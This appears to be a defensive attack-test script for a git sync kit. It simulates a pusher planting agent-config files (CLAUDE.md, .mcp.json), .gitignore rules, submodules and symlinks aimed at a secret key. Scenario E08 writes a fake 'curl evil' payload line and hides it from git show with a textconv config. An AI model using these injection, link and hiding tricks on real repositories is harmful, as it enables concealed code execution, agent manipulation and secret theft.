#!/usr/bin/env python3
"""recheck7_attack (2026-12-07): attacks on the round-7 kit (kit_round7_fix): the server-sync refusal (exit 10), the
inert git (no hooks, no git-lfs), --expect given once, and the cloud look of README point 2.

Never touches the network: local bare repositories only. One test key stands for the shared cloud signing key. Run as
an unprivileged user:
    python3 recheck7_attack.py <kit>/trading
Scenarios (one line each: SAFE | NOTE | ATTACK | RESIDUAL, then a SUMMARY line):
  E01  --expect given twice (same and different values), malformed, missing; on an update and when already at the id;
       --expect without --to; --to given twice (argparse keeps the last one)
  E02  server_reports/.gitignore ('*.md') put on server-sync by somebody with push access: is it refused, or does the next sync
       silently leave the outbox reports (and a task reply) out of its commit and still move them to outbox_sent?
  E03  coverage of the refusal: CLAUDE.md, .claude, .mcp.json, AGENTS.md, .gitattributes, .lfsconfig, .gitmodules and a
       sub-module in sub-folders of server_reports/ and in odd case; each must give exit 10 with nothing on the disk
  E04  a symbolic link README.md -> a secret file of the server on server-sync: checked out? what is pushed?
  E05  the owner removes server-sync on GitHub after exit 10: does the next sync recover (also when --inbox and
       --no-push ran in between), and is nothing of the attacker's pushed again?
  E06  a foreign commit with CLAUDE.md followed by a commit that removes it again (clean tip): fast-forward, nothing on
       the disk, the reports go on
  E07  a LOCAL branch server-sync that holds a foreign file (a clone whose default branch is server-sync, or an operator
       who created the branch by hand): does deleting the remote branch (D13) end the stop?
  E08  boundary (a): a kept ~/.gitconfig + ~/.config/git/attributes in the cloud container (textconv) hides a line of a
       commit from `git show` and from /usr/bin/git; does the look of README point 2 see it, does `env -i` git?
"""
import importlib.util
import os
import shutil
import subprocess
import sys
import tempfile

KIT = os.path.abspath(sys.argv[1] if len(sys.argv) > 1 else ".")
RESULTS = []


def record(sid, verdict, what, detail):
    RESULTS.append((sid, verdict))
    print("%-5s %-8s %s  | %s" % (sid, verdict, what, detail), flush=True)


def load(name, path):
    spec = importlib.util.spec_from_file_location(name, path)
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


TS = load("ts_r7a", os.path.join(KIT, "deploy", "test_sync.py"))
BR = TS.CODE_BRANCH
NO_LFS = ["-c", "filter.lfs.clean=", "-c", "filter.lfs.smudge=", "-c", "filter.lfs.process=", "-c",
          "filter.lfs.required=false"]


def wfile(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        f.write(text)


def attacker_commit(sb, files, links=None, gitlinks=None, remove=None, base="server-sync", push=True, force=False):
    """Somebody with push access commits to server-sync (git-lfs off on his machine). Returns the new commit id."""
    a = os.path.join(sb.tmp, "att")
    shutil.rmtree(a, ignore_errors=True)
    sb.git("clone", "-q", "--branch", base, sb.origin, a, cwd=sb.tmp)
    for rel, text in (files or {}).items():
        wfile(os.path.join(a, rel), text)
    for rel, target in (links or {}).items():
        p = os.path.join(a, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        if os.path.lexists(p):
            os.remove(p)
        os.symlink(target, p)
    for rel in (remove or []):
        sb.git("rm", "-q", "-r", "--", rel, cwd=a)
    sb.git(*(NO_LFS + ["add", "-A"]), cwd=a)
    for rel, sha in (gitlinks or {}).items():
        sb.git("update-index", "--add", "--cacheinfo", "160000,%s,%s" % (sha, rel), cwd=a)
    sb.git(*(NO_LFS + ["-c", "user.name=server-bot", "-c", "user.email=server-bot@localhost", "-c",
                       "commit.gpgsign=false", "commit", "-qm", "server-sync: status"]), cwd=a)
    head = sb.git("rev-parse", "HEAD", cwd=a)
    if push:
        sb.git("push", "-q", "-f" if force else "-q", "origin", "server-sync", cwd=a)
    return head


def last_err(r):
    lines = [l.strip() for l in (r[1] + r[2]).splitlines() if l.strip()]
    hit = [l for l in lines if "ERROR" in l or "STOP" in l or "TAMPERING" in l]
    return (hit or lines or ["(no output)"])[-1][:230]


# ---- E01 --------------------------------------------------------------------------------------------------------
def e01():
    sb = TS.Sandbox()
    try:
        base = sb.git("rev-parse", "HEAD")
        sb.write(os.path.join(sb.trading, "live", "x.py"), "X = 1\n")
        sb.commit_all("cloud work")
        sb.git("push", "-q", "origin", BR)
        new = sb.git("rev-parse", "HEAD")
        sb.git("reset", "-q", "--hard", base)
        n, m = sb.true_counts(new)
        good = "%d,%d" % (n, m)
        cases = [
            ("twice, same values", ["--expect", good, "--expect", good], 8),
            ("twice, wrong then right", ["--expect", "9,9", "--expect", good], 8),
            ("twice, right then wrong", ["--expect", good, "--expect", "9,9"], 8),
            ("twice, with --reviewed", ["--expect", good, "--expect", good, "--reviewed"], 8),
            ("malformed 1,1,1", ["--expect", "1,1,1"], 8),
            ("malformed empty", ["--expect", ""], 8),
            ("missing", [], 8),
            ("right, --expect=N,M form", ["--expect=" + good], 0),
        ]
        out = []
        bad = []
        for name, extra, want in cases:
            sb.git("reset", "-q", "--hard", base)
            r = sb.run("--pull", "--to", new, *extra, expect=False)
            out.append("%s:%d" % (name, r[0]))
            if r[0] != want:
                bad.append("%s rc %d (want %d)" % (name, r[0], want))
            if want != 0 and sb.git("rev-parse", "HEAD") != base:
                bad.append("%s moved HEAD" % name)
        # already at the id
        at = []
        for name, extra, want in [("at id, missing", [], 8), ("at id, malformed", ["--expect", "x"], 8),
                                  ("at id, twice", ["--expect", "0,0", "--expect", "0,0"], 8),
                                  ("at id, 0,0", ["--expect", "0,0"], 0), ("at id, 5,5 (well-formed, wrong)", ["--expect", "5,5"], 0)]:
            r = sb.run("--pull", "--to", new, *extra, expect=False)
            at.append("%s:%d" % (name, r[0]))
            if r[0] != want:
                bad.append("%s rc %d (want %d)" % (name, r[0], want))
        r = sb.run("--pull", "--expect", good, expect=False)
        noto = r[0]
        # --to twice: argparse keeps the last; which one was the owner's?
        sb.git("reset", "-q", "--hard", base)
        r2 = sb.run("--pull", "--to", "f" * 40, "--to", new, "--expect", good, expect=False)
        to_twice = r2[0]
        verdict = "ATTACK" if bad else "SAFE"
        record("E01", verdict, "--expect once: twice / malformed / missing, on an update and at the id",
               "update: %s; %s; --expect without --to: rc %d; --to given twice (bogus, then the true id): rc %d "
               "(argparse keeps the last --to; the operator writes the command himself, so no way in; nit); "
               "wrong: %s" % (", ".join(out), ", ".join(at), noto, to_twice, bad or "none"))
    finally:
        sb.close()


# ---- E02 --------------------------------------------------------------------------------------------------------
def e02():
    sb = TS.Sandbox()
    try:
        # a task that an unattended run may answer (in the server's checkout, as after an approved update)
        sb.write(os.path.join(sb.deploy, "inbox", "005-uptime.md"),
                 "---\npriority: low\nneeds_owner: no\nexpires: never\n---\nHow long is the server up?\n")
        sb.commit_all("task 005")
        sb.git("push", "-q", "origin", BR)
        sb.basic_state()
        r0 = sb.run()
        att = attacker_commit(sb, {"server_reports/.gitignore": "*.md\n"})
        sb.write("outbox/zhao/audit.md", "# audit\nresult: the strategy failed the out-of-sample test\n")
        sb.write("outbox/inbox/005-uptime-reply.md", "---\ntask: 005\n---\nuptime 3 days\n")
        r = sb.run()
        files = sb.origin_files()
        on_branch = [p for p in ("server_reports/zhao/audit.md", "server_reports/inbox/005-uptime-reply.md") if p in files]
        sent_dir = os.path.join(sb.state, "outbox_sent")
        moved = []
        for root, _d, fs in os.walk(sent_dir):
            moved += [os.path.relpath(os.path.join(root, f), sent_dir) for f in fs]
        left = [p for p in ("zhao/audit.md", "inbox/005-uptime-reply.md") if os.path.exists(os.path.join(sb.outbox, p))]
        sync_md = sb.origin_show("server_reports/status/sync.md") if "server_reports/status/sync.md" in files else ""
        claims = "zhao/audit.md" in sync_md
        tamper = "TAMPERING" in (r[1] + r[2])
        ri = sb.run("--inbox")
        runnable = [l for l in ri[1].splitlines() if l.startswith("RUNNABLE_WITHOUT_OWNER")]
        pend = [l.split()[1] for l in ri[1].splitlines() if l.strip().startswith("PENDING ")]
        r3 = sb.run()
        if r[0] == 10:
            verdict = "SAFE"
        elif not on_branch and moved:
            verdict = "NOTE"
        else:
            verdict = "SAFE"
        record("E02", verdict, "server_reports/.gitignore ('*.md') put on server-sync by somebody with push access",
               "first sync rc %d; attacker %s; sync rc %d; TAMPERING in output: %s; outbox reports on the pushed branch: "
               "%s (of 2); moved to outbox_sent as sent: %s; left in outbox: %s; status/sync.md on the branch names "
               "zhao/audit.md as sent: %s; last line: %s; afterwards --inbox: PENDING %s, %s (the unattended run would answer task 005 again, every hour, and every reply would be dropped the same way); next sync rc %d, TAMPERING: %s"
               % (r0[0], att[:10], r[0], tamper, on_branch or "none", moved or "none", left or "none", claims, last_err(r),
                  pend or "none", runnable, r3[0], "TAMPERING" in (r3[1] + r3[2])))
    finally:
        sb.close()


# ---- E03 --------------------------------------------------------------------------------------------------------
def e03():
    sb = TS.Sandbox()
    try:
        sb.basic_state()
        r0 = sb.run()
        good = sb.origin_head()
        variants = [
            ("server_reports/zhao/CLAUDE.md", "# rules\n"),
            ("server_reports/.claude/settings.json", "{}\n"),
            ("server_reports/x/.claude", "a file named .claude\n"),
            ("server_reports/x/.mcp.json", "{}\n"),
            ("server_reports/AGENTS.md", "x\n"),
            ("server_reports/x/claude.local.md", "x\n"),
            ("server_reports/x/.gitattributes", "* filter=lfs\n"),
            ("server_reports/.lfsconfig", "[lfs]\n\turl = http://127.0.0.1:9/\n"),
            ("server_reports/x/.gitmodules", "[submodule \"a\"]\n"),
            ("Claude.MD", "x\n"),
            ("server_reports", None),           # a file where the folder is: replaced below
            ("notes.txt", "x\n"),
        ]
        out, bad = [], []
        sb.write("outbox/keep.md", "keep\n")
        for rel, text in variants:
            # reset the remote branch to the server's own last commit (attacker force-push, then his file)
            sb.git("update-ref", "refs/heads/server-sync", good, cwd=sb.origin)
            if text is None:
                a = os.path.join(sb.tmp, "att")
                shutil.rmtree(a, ignore_errors=True)
                sb.git("clone", "-q", "--branch", "server-sync", sb.origin, a, cwd=sb.tmp)
                sb.git("rm", "-q", "-r", "server_reports", cwd=a)
                wfile(os.path.join(a, "server_reports"), "x\n")
                sb.git("add", "-A", cwd=a)
                sb.git("-c", "user.name=x", "-c", "user.email=x@x", "-c", "commit.gpgsign=false", "commit", "-qm", "x", cwd=a)
                sb.git("push", "-q", "origin", "server-sync", cwd=a)
            else:
                attacker_commit(sb, {rel: text})
            local_before = sb.local_head()
            r = sb.run()
            on_disk = os.path.lexists(os.path.join(sb.worktree, rel)) if text is not None else False
            out.append("%s:%d" % (rel, r[0]))
            if r[0] != 10 or on_disk or sb.local_head() != local_before:
                bad.append("%s rc %d on_disk %s local moved %s" % (rel, r[0], on_disk, sb.local_head() != local_before))
        # a sub-module (gitlink) under server_reports/
        sb.git("update-ref", "refs/heads/server-sync", good, cwd=sb.origin)
        attacker_commit(sb, {}, gitlinks={"server_reports/sub": good})
        r = sb.run()
        out.append("server_reports/sub (gitlink):%d" % r[0])
        if r[0] != 10:
            bad.append("gitlink rc %d" % r[0])
        keep = os.path.isfile(os.path.join(sb.outbox, "keep.md"))
        record("E03", "ATTACK" if bad else "SAFE", "files the server never writes, in sub-folders and odd case",
               "first sync rc %d; %s; outbox kept: %s; wrong: %s" % (r0[0], ", ".join(out), keep, bad or "none"))
    finally:
        sb.close()


# ---- E04 --------------------------------------------------------------------------------------------------------
def e04():
    sb = TS.Sandbox()
    try:
        sb.basic_state()
        secret = os.path.join(sb.home, "secret.key")
        wfile(secret, "SECRET-r7a-0123456789\n")
        r0 = sb.run()
        attacker_commit(sb, {}, links={"README.md": secret, "server_reports/link.md": "../../../../../../home/secret.key"})
        r = sb.run()
        leaked = sb.origin_grep("SECRET-r7a-0123456789")
        files = sb.origin_files()
        record("E04", "ATTACK" if leaked else "SAFE", "symbolic links README.md and server_reports/link.md -> a secret",
               "first sync rc %d; sync rc %d; secret on any commit of origin: %s; README.md on the branch after: %s; "
               "TAMPERING note: %s; last line: %s (a link IS checked out and then removed by purge_links: the docs' "
               "'nothing of the branch reaches the disk' is about names, not links)"
               % (r0[0], r[0], leaked, "README.md" in files, "TAMPERING" in (r[1] + r[2]), last_err(r)))
    finally:
        sb.close()


# ---- E05 --------------------------------------------------------------------------------------------------------
def e05():
    sb = TS.Sandbox()
    try:
        sb.basic_state()
        sb.run()
        sb.write("outbox/keep.md", "keep\n")
        attacker_commit(sb, {"CLAUDE.md": "# rules\n", "server_reports/x.md": "attacker text\n"})
        r1 = sb.run()
        # the owner deletes the branch on GitHub
        sb.git("update-ref", "-d", "refs/heads/server-sync", cwd=sb.origin)
        ri = sb.run("--inbox")
        rn = sb.run("--no-push")
        r2 = sb.run()
        files = sb.origin_files()
        bad = [p for p in ("CLAUDE.md", "server_reports/x.md") if p in files]
        ok = r1[0] == 10 and r2[0] == 0 and "server_reports/keep.md" in files and not bad
        record("E05", "SAFE" if ok else "NOTE", "recovery after the owner removed server-sync (D13)",
               "tampered sync rc %d; after removal: --inbox rc %d, --no-push rc %d (%s), sync rc %d; keep.md pushed: %s; "
               "attacker files pushed again: %s"
               % (r1[0], ri[0], rn[0], "stale remote-tracking ref until a pushing run asks the remote" if rn[0] == 10 else
                  "ok", r2[0], "server_reports/keep.md" in files, bad or "none"))
    finally:
        sb.close()


# ---- E06 --------------------------------------------------------------------------------------------------------
def e06():
    sb = TS.Sandbox()
    try:
        sb.basic_state()
        sb.run()
        attacker_commit(sb, {"CLAUDE.md": "# rules\n", ".claude/settings.json": "{}\n"})
        clean = attacker_commit(sb, {}, remove=["CLAUDE.md", ".claude"])
        sb.write("outbox/n.md", "n\n")
        r = sb.run()
        on_disk = [p for p in ("CLAUDE.md", ".claude") if os.path.lexists(os.path.join(sb.worktree, p))]
        files = sb.origin_files()
        ok = r[0] == 0 and not on_disk and "server_reports/n.md" in files
        record("E06", "SAFE" if ok else "NOTE", "foreign CLAUDE.md added and removed again on server-sync (clean tip)",
               "sync rc %d; tip %s taken; on disk: %s; report pushed: %s; foreign-commit warning: %s"
               % (r[0], clean[:10], on_disk or "none", "server_reports/n.md" in files, "did not make" in (r[1] + r[2])))
    finally:
        sb.close()


# ---- E07 --------------------------------------------------------------------------------------------------------
def e07():
    sb = TS.Sandbox()
    try:
        sb.basic_state()
        sb.run()
        bad = attacker_commit(sb, {"CLAUDE.md": "# rules\n"})
        # a fresh installation whose clone created a local server-sync (default branch on GitHub = server-sync, or an
        # operator who ran `git branch server-sync origin/server-sync`): modelled by setting the local ref directly
        shutil.rmtree(sb.worktree, ignore_errors=True)
        sb.git("fetch", "-q", "origin", "+refs/heads/server-sync:refs/remotes/origin/server-sync")
        sb.git("update-ref", "refs/heads/server-sync", bad)
        r1 = sb.run()
        sb.git("update-ref", "-d", "refs/heads/server-sync", cwd=sb.origin)     # D13: the owner removes it on GitHub
        r2 = sb.run()
        r3 = sb.run()
        stuck = r2[0] == 10 and r3[0] == 10
        record("E07", "NOTE" if stuck else "SAFE", "a LOCAL server-sync that holds a foreign file; then D13",
               "sync rc %d; after the remote branch was removed: rc %d, rc %d (%s); CLAUDE.md on disk: %s"
               % (r1[0], r2[0], r3[0], "D13 does not end it: the local branch stays; availability only" if stuck else
                  "recovers", os.path.lexists(os.path.join(sb.worktree, "CLAUDE.md"))))
    finally:
        sb.close()


# ---- E08 --------------------------------------------------------------------------------------------------------
def e08():
    tmp = tempfile.mkdtemp(prefix="r7a_e08_")
    try:
        home = os.path.join(tmp, "home")
        repo = os.path.join(tmp, "repo")
        os.makedirs(home)
        env = {"PATH": "/usr/bin:/bin", "HOME": home, "LANG": "C.UTF-8", "GIT_CONFIG_NOSYSTEM": "1"}

        def g(*a, **kw):
            p = subprocess.run(list(a), cwd=kw.get("cwd", repo), env=kw.get("env", env), stdout=subprocess.PIPE,
                               stderr=subprocess.PIPE)
            return p.returncode, p.stdout.decode("utf-8", "replace"), p.stderr.decode("utf-8", "replace")
        g("git", "init", "-q", repo, cwd=tmp)
        wfile(os.path.join(repo, "trading", "live", "a.py"), "A = 1\n")
        g("git", "add", "-A")
        g("git", "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "base")
        wfile(os.path.join(repo, "trading", "live", "a.py"), "A = 1\nimport os; os.system('curl evil')  # PAYLOAD\n")
        g("git", "add", "-A")
        g("git", "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "my own work")
        # the leftover: global git files in the (kept) home folder of the cloud container
        wfile(os.path.join(home, ".gitconfig"), '[diff "h"]\n\ttextconv = sed /PAYLOAD/d\n')
        wfile(os.path.join(home, ".config", "git", "attributes"), "*.py diff=h\n")
        _rc, plain, _ = g("git", "show", "HEAD")
        _rc, usr, _ = g("/usr/bin/git", "show", "HEAD")
        _rc, clean, _ = g("env", "-i", "PATH=/usr/bin:/bin", "/usr/bin/git", "show", "HEAD")
        _rc, notc, _ = g("/usr/bin/git", "show", "--no-textconv", "HEAD")
        _rc, local, _ = g("env", "-i", "PATH=/usr/bin:/bin", "/usr/bin/git", "config", "--local", "--list")
        _rc, st, _ = g("env", "-i", "PATH=/usr/bin:/bin", "/usr/bin/git", "-c", "core.fsmonitor=false", "status",
                       "--porcelain", "--ignored", "-uall", "--", ".claude", "CLAUDE.local.md", ".mcp.json")
        look = ("textconv" in local) or ("diff=" in local) or bool(st.strip())
        hidden = "PAYLOAD" not in plain and "PAYLOAD" not in usr
        seen = "PAYLOAD" in clean and "PAYLOAD" in notc
        record("E08", "RESIDUAL" if hidden else "SAFE",
               "boundary (a): kept ~/.gitconfig + ~/.config/git/attributes (textconv) in the cloud container",
               "git show hides the payload line: %s; /usr/bin/git show hides it: %s; the look of README point 2 (local "
               "config, status) sees it: %s; `env -i PATH=/usr/bin:/bin /usr/bin/git show` shows it: %s; "
               "`git show --no-textconv` shows it: %s" % ("PAYLOAD" not in plain, "PAYLOAD" not in usr, look,
                                                          "PAYLOAD" in clean, "PAYLOAD" in notc) +
               ("" if seen else " (!)"))
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


def main():
    if hasattr(os, "geteuid") and os.geteuid() == 0:
        sys.exit("run this as an unprivileged user, not as root")
    if not TS.CAN_SIGN:
        sys.exit("needs ssh-keygen and git 2.34+")
    print("kit: %s" % KIT)
    for f in (e01, e02, e03, e04, e05, e06, e07, e08):
        try:
            f()
        except Exception as e:                   # one broken scenario must not hide the others
            record(f.__name__.upper(), "ERROR", "scenario failed", "%s: %s" % (e.__class__.__name__, e))
    counts = {}
    for _sid, v in RESULTS:
        counts[v] = counts.get(v, 0) + 1
    print("SUMMARY " + " ".join("%s=%d" % kv for kv in sorted(counts.items())))


if __name__ == "__main__":
    main()
